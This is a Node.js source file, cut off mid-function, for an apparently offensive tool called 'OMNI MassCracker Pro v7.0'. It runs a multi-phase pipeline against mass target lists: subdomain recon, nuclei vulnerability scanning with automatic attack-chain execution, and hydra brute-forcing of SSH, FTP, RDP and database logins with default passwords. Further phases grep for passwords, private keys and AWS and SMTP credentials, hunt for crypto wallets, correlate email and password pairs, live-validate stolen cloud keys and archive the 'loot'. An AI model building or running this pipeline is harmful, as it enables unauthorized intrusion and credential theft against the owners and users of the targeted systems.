const fs = require('fs');
const path = require('path');
const { spawn } = require('child_process');
const crypto = require('crypto');
const LootTriage = require('./loot-triage');
const MasscrackExtractorV7 = require('./masscrack-extractor-v7');

/**
 * OMNI MassCracker Pro v7.0
 * Pipeline 10 phases + Auto Loot Triage v1.0 + Extractor Elite v7.0
 * Extraction chirurgicale, résultats structurés JSON, triage automatique
 * + Wallet hunting, SMTP brut, AWS validation, JWT decoding
 */
class MassCrackerPro {
  constructor(outputDir = './output/masscrack', extraModules = {}) {
    this.outputDir = outputDir;
    if (!fs.existsSync(outputDir)) fs.mkdirSync(outputDir, { recursive: true });
    this.jobs = new Map();
    this.PENTEST_DIR = '/home/mass/pentest';
    this.jobTTL = extraModules.jobTTL || 3600000; // 1h TTL par défaut
    this._cleanupInterval = setInterval(() => this._cleanupStaleJobs(), 600000); // cleanup toutes les 10min

    // Modules contextuels (optionnels — backward compat)
    this.orchestrator = extraModules.orchestrator || null;
    this.targetProfiler = extraModules.targetProfiler || null;
    this.chainBuilder = extraModules.chainBuilder || null;
    this.cloudAssessor = extraModules.cloudAssessor || null;
    this.postExploit = extraModules.postExploit || null;
    this.adAssessor = extraModules.adAssessor || null;
    this.bypassEngine = extraModules.bypassEngine || null;
    this.rag = extraModules.rag || null;
    this.reportWriter = extraModules.reportWriter || null;
    this.RESOLVERS = path.join(this.PENTEST_DIR, 'resolvers.txt');
    this.TOOLS = {
      subfinder: '/home/mass/go/bin/subfinder',
      httpx: '/home/mass/go/bin/httpx',
      nuclei: '/home/mass/go/bin/nuclei',
      katana: '/home/mass/go/bin/katana',
      gau: '/home/mass/go/bin/gau',
      massdns: '/usr/local/bin/massdns',
      trufflehog: '/home/mass/.local/bin/trufflehog',
      gobuster: '/home/mass/go/bin/gobuster',
      amass: '/home/mass/go/bin/amass',
      dig: '/usr/bin/dig',
    };
  }

  generateJobId() {
    return 'mc_' + crypto.randomBytes(4).toString('hex') + '_' + Date.now();
  }

  spawnCmd(cmd, timeoutMin = 60, onLine) {
    return new Promise((resolve) => {
      const proc = spawn(cmd, { shell: true, stdio: ['ignore', 'pipe', 'pipe'] });
      let killed = false;
      let stdout = '', stderr = '';
      const timer = setTimeout(() => {
        killed = true;
        proc.kill('SIGKILL');
        resolve({ code: 1, stdout, stderr, killed: true, signal: 'TIMEOUT' });
      }, timeoutMin * 60 * 1000);
      if (onLine) {
        let buffer = '';
        proc.stdout.on('data', d => {
          buffer += d.toString();
          let lines = buffer.split('\n');
          buffer = lines.pop();
          lines.forEach(l => { if (l.trim()) onLine(l.trim()); });
        });
        proc.stdout.on('end', () => { if (buffer.trim()) onLine(buffer.trim()); });
      } else {
        proc.stdout.on('data', d => { stdout += d.toString(); });
      }
      proc.stderr.on('data', d => { stderr += d.toString(); });
      proc.on('close', (code) => {
        if (!killed) clearTimeout(timer);
        resolve({ code: code ?? 0, stdout, stderr, killed: false });
      });
      proc.on('error', err => {
        clearTimeout(timer);
        resolve({ code: 1, stdout, stderr, error: err.message });
      });
    });
  }

  countLines(file) {
    try {
      const data = fs.readFileSync(file, 'utf8');
      return data.split('\n').filter(l => l.trim()).length;
    } catch { return 0; }
  }

  touchFile(file) {
    try { fs.accessSync(file); } catch { fs.writeFileSync(file, '\n'); }
  }

  async startJob(targetsFile, options = {}) {
    const jobId = this.generateJobId();
    const W = path.join(this.outputDir, jobId);
    fs.mkdirSync(W, { recursive: true });

    const targetName = targetsFile.replace(/.*\//, '').replace(/\.txt$/, '');
    const job = {
      id: jobId, status: 'running', startTime: Date.now(),
      workDir: W, phases: [], logs: [],
      target: targetName,
      results: {
        recon: {}, probe: {}, crawl: {}, vulns: {},
        aws: { count: 0, items: [] },
        smtp: { count: 0, items: [] },
        db: { count: 0, items: [] },
        secrets: { count: 0, items: [] },
        passwords: { count: 0, items: [] },
        tokens: { count: 0, items: [] },
        emails: { count: 0, items: [] },
        privateKeys: { count: 0, items: [] },
        cloud: { count: 0, items: [] },
        totalLootFiles: [],
      },
      targetProfile: null,
      wafDetected: null,
      executedChains: [],
      config: {
        subfinderThreads: options.subfinderThreads ?? 250,
        httpxThreads: options.httpxThreads ?? 400,
        httpxRate: options.httpxRate ?? 1000,
        nucleiConcurrency: options.nucleiConcurrency ?? 150,
        nucleiBulk: options.nucleiBulk ?? 100,
        katanaConcurrency: options.katanaConcurrency ?? 50,
        katanaDepth: options.katanaDepth ?? 3,
        enableRecon: options.enableRecon !== false,
        enableProbe: options.enableProbe !== false,
        enableCrawl: options.enableCrawl !== false,
        enableNuclei: options.enableNuclei !== false,
        enableSecrets: options.enableSecrets !== false,
        enableAws: options.enableAws !== false,
        enableSmtp: options.enableSmtp !== false,
        enableLoot: options.enableLoot !== false,
        enableCrack: options.enableCrack !== false,
      }
    };
    this.jobs.set(jobId, job);

    // Lancer le pipeline en arrière-plan (fire-and-forget avec suivi)
    this._runPipeline(job, targetsFile).catch(err => {
      job.status = 'error';
      job.error = err.message;
      job.endTime = Date.now();
    });

    return { jobId, status: 'queued', workDir: W };
  }

  async _runPipeline(job, targetsFile) {
    const W = job.workDir;
    const opts = job.config;
    const log = (msg) => {
      job.logs.push({ time: Date.now(), level: 'info', msg });
    };

    try {
      // PHASE 0: Setup + Cleanup
      log('PHASE 0: Loading and cleaning targets...');
      const targetFile = path.join(W, 'targets.txt');
      fs.copyFileSync(targetsFile, targetFile);
      await this.spawnCmd(`sed -i '/^$/d; s/[[:space:]]//g' "${targetFile}"`);
      await this.spawnCmd(`sort -u "${targetFile}" -o "${targetFile}"`);
      const totalTargets = this.countLines(targetFile);
      job.results.recon.totalTargets = totalTargets;
      log(`Loaded ${totalTargets} targets`);
      if (totalTargets === 0) { job.status = 'completed'; job.endTime = Date.now(); return; }

      // PHASE 1: MassDNS + Subfinder
      if (!opts.enableRecon) {
        log('PHASE 1: Skipped (enableRecon=false)');
        // Still create empty files for downstream compatibility
        this.touchFile(`${W}/all_subs.txt`);
        await this.spawnCmd(`echo "${targetFile}" > "${W}/all_subs.txt"`);
        const totalSubs = this.countLines(`${W}/all_subs.txt`);
        job.results.recon.totalSubs = totalSubs;
      } else {
      job.status = 'recon';
      log('PHASE 1: Mass Recon (Subfinder + MassDNS + GAU)...');
      this.touchFile(`${W}/massdns_raw.txt`);
      this.touchFile(`${W}/subs.txt`);
      this.touchFile(`${W}/gau_urls.txt`);
      await Promise.all([
        this.spawnCmd(`"${this.TOOLS.massdns}" -r "${this.RESOLVERS}" -t A -o S -s 50000 -w "${W}/massdns_raw.txt" "${targetFile}"`, 30),
        this.spawnCmd(`"${this.TOOLS.subfinder}" -dL "${targetFile}" -t ${opts.subfinderThreads} -all -silent -o "${W}/subs.txt"`, 30),
        this.spawnCmd(`cat "${targetFile}" | "${this.TOOLS.gau}" --threads 50 --subs --o "${W}/gau_urls.txt"`, 30),
      ]);
      await this.spawnCmd(`cat "${W}/subs.txt" "${W}/massdns_raw.txt" | grep -oP '[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}' | sort -u > "${W}/all_subs.txt"`);
      const totalSubs = this.countLines(`${W}/all_subs.txt`);
      job.results.recon.totalSubs = totalSubs;
      log(`Phase 1 complete: ${totalSubs} subdomains`);
      } // end enableRecon

      // PHASE 2: HTTPX Mass Probe
      if (!opts.enableProbe) {
        log('PHASE 2: Skipped (enableProbe=false)');
        job.results.probe.liveCount = 0;
        job.results.probe.file = '';
      } else {
      job.status = 'probe';
      log('PHASE 2: HTTPX Mass Probe...');
      await this.spawnCmd(`"${this.TOOLS.httpx}" -l "${W}/all_subs.txt" -t ${opts.httpxThreads} -rl ${opts.httpxRate} -silent -sc -td -o "${W}/live_full.txt"`, 20);
      await this.spawnCmd(`"${this.TOOLS.httpx}" -l "${W}/all_subs.txt" -t ${opts.httpxThreads} -rl ${opts.httpxRate} -silent -o "${W}/live.txt"`, 20);
      const liveCount = this.countLines(`${W}/live.txt`);
      job.results.probe.liveCount = liveCount;
      job.results.probe.file = `${W}/live.txt`;
      log(`Phase 2 complete: ${liveCount} live hosts`);
      if (liveCount === 0) { job.status = 'completed'; job.endTime = Date.now(); return; }
      } // end enableProbe

      // WAF Detection Hook (Bypass Engine)
      if (this.bypassEngine) {
        log('[HOOK] WAF detection...');
        try {
          const wafResult = await this.bypassEngine.run(job.target, {
            headers: this._readLines(`${W}/live_full.txt`).slice(0, 10)
          });
          if (wafResult?.wafProfile?.detected) {
            job.wafDetected = wafResult.wafProfile.type;
            log(`[HOOK] WAF detected: ${wafResult.wafProfile.type}`);
          } else {
            log('[HOOK] No WAF detected');
          }
        } catch (e) {
          log(`[HOOK] WAF detection warning: ${e.message}`);
        }
      }

      // HOOK 1: Target Profiling (après Phase 2)
      if (this.targetProfiler) {
        log('[HOOK] Target profiling...');
        try {
          const reconResults = { subdomains: this._readLines(`${W}/all_subs.txt`) };
          const probeResults = { liveFull: this._readLines(`${W}/live_full.txt`) };
          const profile = await this.targetProfiler.profile(
            targetsFile.replace(/.*\//, '').replace(/\.txt$/, ''),
            reconResults, probeResults, job
          );
          job.targetProfile = profile;
          log(`[HOOK] Target type: ${profile.type} (confidence: ${profile.confidence})`);
          if (profile.type !== 'generic') {
            log(`[HOOK] Risk factors: ${profile.riskFactors?.slice(0, 3).join(', ')}`);
          }
        } catch (e) {
          log(`[HOOK] Target profiling warning: ${e.message}`);
        }
      }

      // HOOK 2: Decision Gate avant Phase 3
      if (this.orchestrator) {
        const gate = await this.orchestrator.decisionGate(3, job, { targetProfile: job.targetProfile });
        if (!gate.run) {
          log(`[GATE] Phase 3 skipped: ${gate.reason}`);
          if (gate.skipReason === 'no_live_hosts') { job.status = 'completed'; job.endTime = Date.now(); return; }
        } else if (gate.adjustedParams) {
          Object.assign(opts, gate.adjustedParams);
          log(`[GATE] Phase 3 adjusted: ${JSON.stringify(gate.adjustedParams)}`);
        }
      }

      // PHASE 3: Deep Crawl (Katana + GAU)
      job.status = 'crawl';
      log('PHASE 3: Deep Crawling (Katana + GAU sensitive)...');
      if (opts.enableCrawl) {
        this.touchFile(`${W}/katana_out.txt`);
        this.touchFile(`${W}/sensitive_urls.txt`);
        await Promise.all([
          this.spawnCmd(`"${this.TOOLS.katana}" -l "${W}/live.txt" -d ${opts.katanaDepth} -jc -kf all -c ${opts.katanaConcurrency} -silent -o "${W}/katana_out.txt"`, 30),
          this.spawnCmd(`grep -Ei "\\.env|\\.bak|\\.zip|\\.git|config\\.|admin|login|backup|secret|api|token|\\.sql|\\.log|\\.xml" "${W}/gau_urls.txt" > "${W}/sensitive_urls.txt"`, 10),
        ]);
        await this.spawnCmd(`cat "${W}/katana_out.txt" "${W}/sensitive_urls.txt" "${W}/gau_urls.txt" | sort -u > "${W}/all_endpoints.txt"`);
        job.results.crawl.endpoints = this.countLines(`${W}/all_endpoints.txt`);
        job.results.crawl.sensitive = this.countLines(`${W}/sensitive_urls.txt`);
      } else {
        await this.spawnCmd(`cat "${W}/live.txt" "${W}/gau_urls.txt" | sort -u > "${W}/all_endpoints.txt"`);
      }
      log(`Phase 3 complete`);

      // HOOK 2: Decision Gate avant Phase 4
      if (this.orchestrator) {
        const gate = await this.orchestrator.decisionGate(4, job, { targetProfile: job.targetProfile });
        if (!gate.run) {
          log(`[GATE] Phase 4 skipped: ${gate.reason}`);
          if (gate.skipReason === 'no_targets') { job.status = 'completed'; job.endTime = Date.now(); return; }
        } else if (gate.adjustedParams) {
          Object.assign(opts, gate.adjustedParams);
          log(`[GATE] Phase 4 adjusted: ${JSON.stringify(gate.adjustedParams)}`);
        }
      }

      // PHASE 4: Nuclei Mega-Scan
      job.status = 'vulns';
      if (opts.enableNuclei) {
        log('PHASE 4: Nuclei Mega-Scan...');
        this.touchFile(`${W}/vulns_critical.txt`);
        this.touchFile(`${W}/vulns_exploit.txt`);

        // HOOK 3: Adaptive Watcher pendant Phase 4
        let watcher = null;
        const onNucleiLine = this.orchestrator ? (line) => {
          if (watcher) watcher.onLine(line);
        } : undefined;

        if (this.orchestrator) {
          watcher = this.orchestrator.createAdaptiveWatcher(job, {
            target: targetsFile, targetProfile: job.targetProfile,
            chainBuilder: this.chainBuilder
          });
        }

        await Promise.all([
          this.spawnCmd(`"${this.TOOLS.nuclei}" -l "${W}/live.txt" -severity critical,high -c ${opts.nucleiConcurrency} -bs ${opts.nucleiBulk} -o "${W}/vulns_critical.txt"`, 45, onNucleiLine),
          this.spawnCmd(`"${this.TOOLS.nuclei}" -l "${W}/live.txt" -tags rce,lfi,ssti,sqli,xss,ssrf,idor,auth-bypass -c ${opts.nucleiConcurrency} -o "${W}/vulns_exploit.txt"`, 45, onNucleiLine),
        ]);
        await this.spawnCmd(`cat "${W}/vulns_critical.txt" "${W}/vulns_exploit.txt" | sort -u > "${W}/all_vulns.txt"`);
        job.results.vulns.allVulns = this.countLines(`${W}/all_vulns.txt`);
        job.results.vulns.critical = this.countLines(`${W}/vulns_critical.txt`);
        log(`Phase 4 complete: ${job.results.vulns.allVulns} vulns`);

        if (watcher) {
          const wSummary = watcher.getSummary();
          if (wSummary.triggeredActions.length > 0) {
            log(`[WATCHER] ${wSummary.triggeredActions.length} actions triggered during nuclei scan`);
          }
        }

        // HOOK 4: Chain Builder (après Phase 4)
        if (this.chainBuilder && job.targetProfile) {
          log('[HOOK] Evaluating attack chains...');
          try {
            const vulns = this._readLines(`${W}/all_vulns.txt`).map(l => ({
              raw: l, type: l.split(':')[2] || 'unknown',
              severity: l.split(':')[3] || 'info',
              endpoint: l.split(':')[0] || ''
            }));
            const findings = this._parseFindingsForChains(vulns);
            const chains = await this.chainBuilder.evaluate(findings, job.targetProfile);
            job.executedChains = [];

            for (const chain of chains.filter(c => c.probability > 0.5)) {
              log(`[CHAIN] Attempting: ${chain.id || chain.name} (prob: ${chain.probability})`);
              try {
                const result = await this.chainBuilder.executeChain(chain.id || chain.name, {
                  target: job.target, findings, job, source: 'masscrack_pipeline'
                });
                job.executedChains.push({ chain: chain.id || chain.name, status: result.success ? 'success' : 'failed', result });
                log(`[CHAIN] → ${result.success ? 'SUCCESS' : 'FAILED'}`);
              } catch (chainErr) {
                job.executedChains.push({ chain: chain.id || chain.name, status: 'error', error: chainErr.message });
              }
            }
          } catch (e) {
            log(`[HOOK] Chain evaluation warning: ${e.message}`);
          }
        }
      }

      // HOOK 2: Decision Gate avant Phase 5
      if (this.orchestrator) {
        const gate = await this.orchestrator.decisionGate(5, job, { targetProfile: job.targetProfile });
        if (gate.adjustedParams) Object.assign(opts, gate.adjustedParams);
        if (!gate.run) { log(`[GATE] Phase 5 skipped: ${gate.reason}`); }
      }

      // PHASE 5: Secrets & Cloud Hunt (AWS, SMTP, DB, Tokens)
      job.status = 'cloud';
      log('PHASE 5: Cloud & Secret Hunting...');
      this.touchFile(`${W}/aws_raw.txt`);
      this.touchFile(`${W}/smtp_raw.txt`);
      this.touchFile(`${W}/db_raw.txt`);
      this.touchFile(`${W}/tokens_raw.txt`);
      this.touchFile(`${W}/trufflehog_raw.jsonl`);
      this.touchFile(`${W}/cloud_raw.txt`);

      // Construire la liste des fichiers à scanner (exclure les listes volumineuses)
      const grepExclude = '--exclude=all_subs.txt --exclude=live.txt --exclude=live_full.txt --exclude=all_endpoints.txt --exclude=all_vulns.txt --exclude=vulns_critical.txt --exclude=vulns_exploit.txt --exclude=katana_out.txt --exclude=gau_urls.txt --exclude=sensitive_urls.txt --exclude=results.json --exclude=loot_structured.json';
      const hunts = [
        // AWS Keys (AKIA, ASIA, etc.)
        this.spawnCmd(`grep -r ${grepExclude} -Eohi "(AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}|aws_secret_access_key|aws_access_key|aws_session_token|AWS_SECRET|AWS_ACCESS|AWS_KEY)" "${W}/extracted_v7" "${W}" 2>/dev/null | sort -u > "${W}/aws_raw.txt"`, 15),
        // SMTP / Mail
        this.spawnCmd(`grep -r ${grepExclude} -Eohi "(smtp_host|smtp_port|smtp_user|smtp_pass|smtp_password|mail_host|mail_port|mail_user|mail_pass|email_host|email_port|email_user|email_pass|sendgrid|mailgun|postmark|sparkpost|SES|MAIL_USERNAME|MAIL_PASSWORD|SMTP_USERNAME|SMTP_PASSWORD|EMAIL_HOST_USER|EMAIL_HOST_PASSWORD)" "${W}" 2>/dev/null | sort -u > "${W}/smtp_raw.txt"`, 15),
        // DB Creds
        this.spawnCmd(`grep -r ${grepExclude} -Eohi "(database|db_host|db_user|db_pass|db_name|mongodb|mysql|postgres|redis|elasticsearch)" "${W}" 2>/dev/null | sort -u > "${W}/db_raw.txt"`, 10),
        // Cloud buckets/S3
        this.spawnCmd(`grep -r ${grepExclude} -Eohi "(s3://|s3\\.amazonaws\\.com|storage\\.googleapis\\.com|blob\\.core\\.windows\\.net|gs://|gcs://)" "${W}" 2>/dev/null | sort -u > "${W}/cloud_raw.txt"`, 10),
      ];

      if (opts.enableSecrets) {
        hunts.push(this.spawnCmd(`"${this.TOOLS.trufflehog}" filesystem "${W}" --json 2>/dev/null > "${W}/trufflehog_raw.jsonl"`, 30));
      }
      await Promise.all(hunts);

      // Parse structuré des résultats
      this._parseAWS(W, job);
      this._parseSMTP(W, job);
      this._parseDB(W, job);
      this._parseTokens(W, job);
      this._parseCloud(W, job);
      if (opts.enableSecrets) this._parseTrufflehog(W, job);

      log(`Phase 5 complete`);

      // HOOK 5: Cloud Assessor (validation des clés cloud trouvées)
      if (this.cloudAssessor && (job.results.aws.count > 0 || job.results.cloud.count > 0 || job.results.secrets.count > 0)) {
        log('[HOOK] Assessing cloud findings...');
        try {
          const cloudFindings = [
            ...job.results.aws.items.map(i => ({ ...i, type: 'aws' })),
            ...job.results.cloud.items.map(i => ({ ...i, type: 'cloud' })),
            ...job.results.secrets.items.map(i => ({ ...i, type: 'secret' })),
          ];
          const cloudResult = await this.cloudAssessor.assess(cloudFindings, { target: job.target });
          job.results.cloudAssessment = cloudResult;
          if (cloudResult.totalValid > 0) {
            log(`[HOOK] ${cloudResult.totalValid} valid cloud key(s) found (severity: ${cloudResult.severity})`);
          }
        } catch (e) {
          log(`[HOOK] Cloud assessment warning: ${e.message}`);
        }
      }

      // PHASE 5.5: Brute-force Extraction (Hydra + FFUF)
      if (opts.enableCrack !== false) {
        log('PHASE 5.5: Brute-force & Directory Fuzzing...');
        const hydraPath = '/usr/bin/hydra';
        const ffufPath = '/usr/local/bin/ffuf';
        const liveHosts = this._readLines(`${W}/live.txt`).slice(0, 20);
        job.results.bruteForce = { count: 0, items: [] };
        job.results.fuzzing = { count: 0, items: [] };

        // FFUF directory fuzzing on live hosts
        if (fs.existsSync(ffufPath) && liveHosts.length > 0) {
          const wordlist = '/home/mass/pentest/wordlists/common.txt';
          if (fs.existsSync(wordlist)) {
            const chunkSize = 3;
            for (let i = 0; i < liveHosts.length; i += chunkSize) {
              const chunk = liveHosts.slice(i, i + chunkSize);
              await Promise.all(chunk.map(async (host) => {
                try {
                  await this.spawnCmd(`"${ffufPath}" -u "${host}/FUZZ" -w "${wordlist}" -c 50 -t 30 -s -o "${W}/ffuf_${Date.now()}.json" 2>/dev/null`, 10);
                } catch {}
              }));
            }
          }
        }

        // Hydra brute-force on common services (if we have live hosts and credentials)
        if (fs.existsSync(hydraPath) && liveHosts.length > 0) {
          const passwordFile = `${W}/loot_passwords.txt`;
          const userFile = `${W}/loot_emails.txt`;
          if (!fs.existsSync(passwordFile)) fs.writeFileSync(passwordFile, 'admin\nroot\nuser\npassword\n123456\n');
          if (!fs.existsSync(userFile)) fs.writeFileSync(userFile, 'admin\nroot\nuser\n');
          const services = ['ssh', 'ftp', 'rdp', 'mysql', 'postgres'];
          for (const host of liveHosts.slice(0, 5)) {
            try {
              const hostname = host.replace(/https?:\/\//, '').split(':')[0];
              for (const svc of services) {
                try {
                  const outFile = `${W}/hydra_${svc}_${hostname}.txt`;
                  await this.spawnCmd(`"${hydraPath}" -L "${userFile}" -P "${passwordFile}" ${svc}://${hostname} -t 4 -o "${outFile}" 2>/dev/null`, 5);
                  const lines = this._readLines(outFile);
                  for (const l of lines) {
                    job.results.bruteForce.items.push({ service: svc, host: hostname, raw: l });
                    job.results.bruteForce.count++;
                  }
                } catch {}
              }
            } catch {}
          }
        }
        log(`Phase 5.5 complete: ${job.results.bruteForce.count} bruteforce hits`);
      }

      // HOOK 2: Decision Gate avant Phase 6
      if (this.orchestrator) {
        const gate = await this.orchestrator.decisionGate(6, job, { targetProfile: job.targetProfile });
        if (gate.adjustedParams) Object.assign(opts, gate.adjustedParams);
        if (!gate.run) { log(`[GATE] Phase 6 skipped: ${gate.reason}`); }
      }

      // PHASE 6: Mega Loot Extraction
      if (!opts.enableLoot) {
        log('PHASE 6: Skipped (enableLoot=false)');
      } else {
      job.status = 'loot';
      log('PHASE 6: Mega Loot Extraction...');
      this.touchFile(`${W}/loot_passwords.txt`);
      this.touchFile(`${W}/loot_emails.txt`);
      this.touchFile(`${W}/loot_private_keys.txt`);

      await Promise.all([
        this.spawnCmd(`grep -rEi "password|passwd|pwd|pass=|mot_de_passe|mdp|secret_key|api_key|apikey|token|bearer|access_token|refresh_token|jwt|auth|secret" "${W}" | head -n 1000 > "${W}/loot_passwords.txt"`, 15),
        this.spawnCmd(`grep -rEohi "[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}" "${W}" 2>/dev/null | sort -u > "${W}/loot_emails.txt"`, 15),
        this.spawnCmd(`grep -rEi "BEGIN (RSA|DSA|EC|OPENSSH) PRIVATE KEY|BEGIN PGP PRIVATE KEY|BEGIN PRIVATE KEY" "${W}" | head -n 200 > "${W}/loot_private_keys.txt"`, 10),
      ]);

      job.results.passwords.count = this._smartCount(`${W}/loot_passwords.txt`);
      job.results.emails.count = this.countLines(`${W}/loot_emails.txt`);
      job.results.privateKeys.count = this._smartCount(`${W}/loot_private_keys.txt`);
      log(`Phase 6 complete`);
      } // end enableLoot

      // PHASE 6.5: Advanced Credential Correlation Engine
      log('PHASE 6.5: Advanced Credential Correlation...');
      try {
        const lootPasswords = this._readLines(`${W}/loot_passwords.txt`);
        const lootEmails = this._readLines(`${W}/loot_emails.txt`);
        const resultsDir = path.join(__dirname, '..', 'output', 'extracted');

        // Try to match emails to passwords
        const correlatedCreds = [];
        if (lootEmails.length > 0 && lootPasswords.length > 0) {
          // Check if any emails appear in structured results
          for (const email of lootEmails.slice(0, 50)) {
            const username = email.split('@')[0];
            // Find passwords that contain the username or nearby
            const matchingPass = lootPasswords.find(p =>
              p.toLowerCase().includes(username.toLowerCase()) ||
              p.toLowerCase().includes(email.split('@')[0].toLowerCase())
            );
            if (matchingPass) {
              const passVal = matchingPass.split(/[:=]\s*/).pop() || matchingPass;
              correlatedCreds.push({ email, password: passVal, confidence: 'medium' });
            }
          }
        }

        // Check elite extractor output for correlated data
        const eliteResults = this._readLines(`${W}/trufflehog_raw.jsonl`);
        let highValueSecrets = 0;
        for (const line of eliteResults) {
          try {
            const j = JSON.parse(line);
            if (j.Verified === true || (j.Raw && j.Raw.length > 30)) highValueSecrets++;
          } catch {}
        }

        job.results.correlation = {
          emailPasswordPairs: correlatedCreds.length,
          highValueSecrets,
          potentialPairs: correlatedCreds.slice(0, 10),
        };
        log(`Phase 6.5 complete: ${correlatedCreds.length} correlated pairs, ${highValueSecrets} high-value secrets`);
      } catch (e) {
        log(`Phase 6.5 warning: ${e.message}`);
      }

      // PHASE 7: Build Loot Report JSON
      job.status = 'report';
      log('PHASE 7: Building structured results...');
      this._buildLootFile(W, job);
      this._buildExploitFile(W, job);

      // PHASE 8: Generate Report + Compress
      log('PHASE 8: Finalizing...');
      const report = this._generateReport(job);
      fs.writeFileSync(path.join(W, 'REPORT.txt'), report);
      fs.writeFileSync(path.join(W, 'results.json'), JSON.stringify(job.results, null, 2));
      const lootJsonPath = path.join(W, 'loot_structured.json');
      fs.writeFileSync(lootJsonPath, JSON.stringify(job.results, null, 2));
      job.results.totalLootFiles = [
        'aws_raw.txt', 'smtp_raw.txt', 'db_raw.txt', 'tokens_raw.txt',
        'cloud_raw.txt', 'loot_passwords.txt', 'loot_emails.txt',
        'loot_private_keys.txt', 'all_vulns.txt', 'all_endpoints.txt',
        'live.txt', 'live_full.txt', 'all_subs.txt', 'results.json', 'loot_structured.json'
      ].map(f => path.join(W, f)).filter(f => fs.existsSync(f));

      const archiveName = `${job.id}.tar.gz`;
      const archivePath = path.join(this.outputDir, archiveName);
      await this.spawnCmd(`tar -czf "${archivePath}" -C "${this.outputDir}" "${job.id}"`, 10);
      job.results.archive = archivePath;
      job.results.archiveSize = fs.statSync(archivePath).size;
      log(`Archive: ${archivePath}`);

      // PHASE 9: AUTO LOOT TRIAGE
      log('PHASE 9: Loot Triage Engine...');
      const triage = new LootTriage();
      const triageRes = await triage.triage(W, path.join(W, 'loot_structured.json'));
      job.results.triage = triageRes;
      log(`Triage complete: ${triageRes.total} credentials extracted`);
      for (const [k, v] of Object.entries(triageRes.categories)) {
        if (v.count > 0) log(`  → ${v.label}: ${v.count}`);
      }

      // PHASE 10: ELITE EXTRACTOR v7 (SMTP brut, wallets, AWS, JWT, cartes)
      log('PHASE 10: Elite Extractor v7 (Deep Fetch + Wallet Hunt + Multi-tool)...');
      const eliteExtractor = new MasscrackExtractorV7({
        deepFetch: true,
        concurrency: 30,
      });
      try {
        const eliteResults = await eliteExtractor.extract(W);
        job.results.elite = eliteResults.summary;
        job.results.eliteDir = path.join(W, 'extracted_v7');
        log(`Elite extraction: ${eliteResults.summary.grand_total_creds} creds, ${eliteResults.summary.wallets.total} wallets`);
      } catch (eliteErr) {
        log(`Elite extractor warning: ${eliteErr.message}`);
        job.results.elite = { error: eliteErr.message };
      }

      // PHASE 10.5: Cloud Key Auto-Validation
      log('PHASE 10.5: Cloud Key Auto-Validation...');
      if (this.cloudAssessor && (job.results.aws.count > 0 || job.results.secrets.count > 0)) {
        try {
          const allItems = [
            ...(job.results.aws.items || []).map(i => ({ ...i, type: 'aws' })),
            ...(job.results.smtp.items || []).map(i => ({ ...i, type: 'smtp' })),
            ...(job.results.secrets.items || []).map(i => ({ ...i, type: 'secret' })),
            ...(job.results.db.items || []).map(i => ({ ...i, type: 'database' })),
          ];
          const result = await this.cloudAssessor.assess(allItems, { target: job.target, validateLive: true });
          job.results.cloudValidation = {
            total: result?.totalValid || 0,
            validKeys: (result?.validItems || []).slice(0, 20),
            severity: result?.severity || 'unknown',
            actionable: (result?.totalValid || 0) > 0,
          };
          if (result?.totalValid > 0) {
            log(`[HOOK] ${result.totalValid} valid/live cloud keys found (severity: ${result.severity})`);
          }
        } catch (e) {
          log(`Phase 10.5 warning: ${e.message}`);
        }
      } else {
        job.results.cloudValidation = { total: 0, validKeys: [], severity: 'none', actionable: false };
        log('Phase 10.5: No cloud keys to validate');
      }

      // HOOK 6: RAG Memory (post-scan)
      if (this.rag) {
        log('[HOOK] Learning from session (RAG)...');
        try {
          await this.rag.learn('masscrack_job', job.id, {
            target: job.target,
            type: job.targetProfile?.type || 'unknown',
            findingsCount: job.results.vulns.allVulns || 0,
            criticalCount: job.results.vulns.critical || 0,
            techniquesUsed: ['subfinder', 'httpx', 'katana', 'nuclei', 'trufflehog'],
            techniquesSuccessful: [
              job.results.aws.count > 0 ? 'aws_keys_extracted' : null,
              job.results.smtp.count > 0 ? 'smtp_creds_found' : null,
              job.results.vulns.critical > 0 ? 'critical_vulns_found' : null,
            ].filter(Boolean),
            chainAttempts: job.executedChains?.map(c => c.chain) || [],
            chainSuccesses: job.executedChains?.filter(c => c.status === 'success').map(c => c.chain) || [],
            duration: elapsed,
            wafDetected: null
          });
          log('[HOOK] RAG memory updated');
        } catch (e) {
          log(`[HOOK] RAG learning warning: ${e.message}`);
        }
      }

      // HOOK 7: Report Writer (CISO report)
      if (this.reportWriter) {
        log('[HOOK] Generating contextual CISO report...');
        try {
          const ragInsights = this.rag ? await this.rag.search(`lessons from ${job.targetProfile?.type || 'generic'} targets`, { category: 'masscrack_job', maxResults: 3 }) : null;
          await this.reportWriter.generate(job.target || targetsFile, {
            findings: job.results,
            chains: job.executedChains || [],
            targetProfile: job.targetProfile,
            ragInsights
          });
          log('[HOOK] CISO report generated');
        } catch (e) {
          log(`[HOOK] Report generation warning: ${e.message}`);
        }
      }

      job.status = 'done';
      job.endTime = Date.now();
      log('PIPELINE COMPLETE');

    } catch (err) {
      job.status = 'error';
      job.error = err.message;
      job.endTime = Date.now();
      log('ERROR: ' + err.message);
    }
  }

  // === PARSEURS CHIRURGICAUX ===

  _parseAWS(W, job) {
    const lines = this._readLines(`${W}/aws_raw.txt`);
    const items = [];
    for (const line of lines) {
      const mKey = line.match(/(AKIA|ASIA)[0-9A-Z]{16}/);
      const mSecret = line.match(/aws_secret_access_key[=\s:]*([A-Za-z0-9/+=]{40,})/i);
      if (mKey) {
        items.push({ type: 'aws_key', raw: line.trim(), key: mKey[0], region_hint: this._inferRegion(line), file: W });
      }
      if (mSecret) {
        items.push({ type: 'aws_secret', raw: line.trim(), value: mSecret[1].slice(0, 20) + '...' });
      }
    }
    job.results.aws.count = items.length;
    job.results.aws.items = items; // Garder les 200 premiers pour le JSON
  }

  _parseSMTP(W, job) {
    const lines = this._readLines(`${W}/smtp_raw.txt`);
    const items = [];
    for (const line of lines) {
      const mHost = line.match(/smtp_host|mail_host|email_host/i);
      const mPass = line.match(/(smtp_password|mail_pass|email_pass|SMTPS?_[A-Z]+PASSWORD|MAIL_[A-Z]+PASSWORD)[=\s:]*(.+)/i);
      if (mHost || mPass) {
        items.push({ type: 'smtp', raw: line.trim(), hasPass: !!mPass });
      }
    }
    job.results.smtp.count = items.length;
    job.results.smtp.items = items.slice(0, 200);
  }

  _parseDB(W, job) {
    const lines = this._readLines(`${W}/db_raw.txt`);
